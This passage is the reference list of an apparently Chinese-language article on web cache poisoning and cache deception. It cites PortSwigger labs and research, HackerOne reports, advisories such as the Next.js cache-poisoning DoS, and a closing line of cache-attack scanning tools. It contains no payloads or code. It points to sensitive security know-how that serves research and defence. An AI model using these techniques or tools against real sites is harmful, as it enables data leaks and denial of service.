- [16] Cracking SameSite for a $2,000 Web Cache Deception — [Cracking SameSite for a $2,000 Web Cache Deception](https://medium.com/@tinopreter/cracking-samesite-for-a-2-000-web-cache-deception-746972278412)
- [17] RFC 9110: Field Names — [RFC 9110: Field Names](https://www.rfc-editor.org/rfc/rfc9110.html#name-field-names)
- [18] PortSwigger lab: Web cache poisoning via a fat GET request — [Lab: Web cache poisoning via a fat GET request](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-fat-get)
- [19] PortSwigger lab: Web cache poisoning via parameter cloaking — [Lab: Parameter cloaking](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-param-cloaking)
- [20] A JPEG, a Race, and a Ghost: Breaking Discourse's Image Pipeline — [A JPEG, a Race, and a Ghost: Breaking Discourse's Image Pipeline](https://www.slcyber.io/research/a-jpeg-a-race-and-a-ghost-breaking-discourses-image-pipeline)
- [21] RubyGems Security Advisory – Possible leak of legacy API keys via improper cache configuration — [Security advisory: Possible leak of legacy API keys via improper cache configuration](https://blog.rubygems.org/2026/07/22/security-advisory-legacy-api-key-leak.html)
- [22] PortSwigger lab: Web cache poisoning with multiple headers — https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers
- [23] PortSwigger lab: Web cache poisoning with an unkeyed cookie — https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-an-unkeyed-cookie
- [24] James Kettle – Practical Web Cache Poisoning — [Practical Web Cache Poisoning](https://portswigger.net/research/practical-web-cache-poisoning)
- [25] HackerOne report #487 – Cache poisoning via X-Forwarded-Host — [HackerOne report #487](https://hackerone.com/reports/487)
- [26] HackerOne report #977851 – Shopify cache poisoning — [HackerOne report #977851](https://hackerone.com/reports/977851)
- [27] HackerOne report #1160407 – GitLab cache poisoning DoS — [HackerOne report #1160407](https://hackerone.com/reports/1160407)
- [D1] CPDoS.org – Cache-Poisoning Denial-of-Service (CPDoS) Attacks — [CPDoS: Cache Poisoned Denial of Service](https://cpdos.org/)
- [D2] Responsible denial of service with web cache poisoning — [Responsible denial of service with web cache poisoning](https://portswigger.net/research/responsible-denial-of-service-with-web-cache-poisoning)
- [D3] Next.js vulnerability can lead to DoS via cache poisoning (CVE-2025-49826 / GHSA-67rr-84xm-4c7r) — [Next.JS vulnerability can lead to DoS via cache poisoning](https://github.com/advisories/GHSA-67rr-84xm-4c7r)
- [U1] Gotta cache 'em all: bending the rules of web cache exploitation — [Gotta cache 'em all: bending the rules of web cache exploitation](https://portswigger.net/research/gotta-cache-em-all)
- [U2] Cloudflare — Default cache behavior and cached extensions — [Default Cache Behavior](https://developers.cloudflare.com/cache/concepts/default-cache-behavior/)
- 工具与在线资源：[Param Miner](https://portswigger.net/bappstore/17d2949a985c4b7ca092728dba871943)；[Web Cache Vulnerability Scanner](https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner)；[toxicache](https://github.com/xhzeem/toxicache)；[CacheDecepHound（cdhound）](https://github.com/g4nkd/cdhound)；[CVE-2021-27577](https://www.cve.org/CVERecord?id=CVE-2021-27577)；[headers.txt（HTTP Archive Vary 头清单，约 2,900 行）](https://gist.github.com/iustin24/92a5ba76ee436c85716f003dda8eecc6)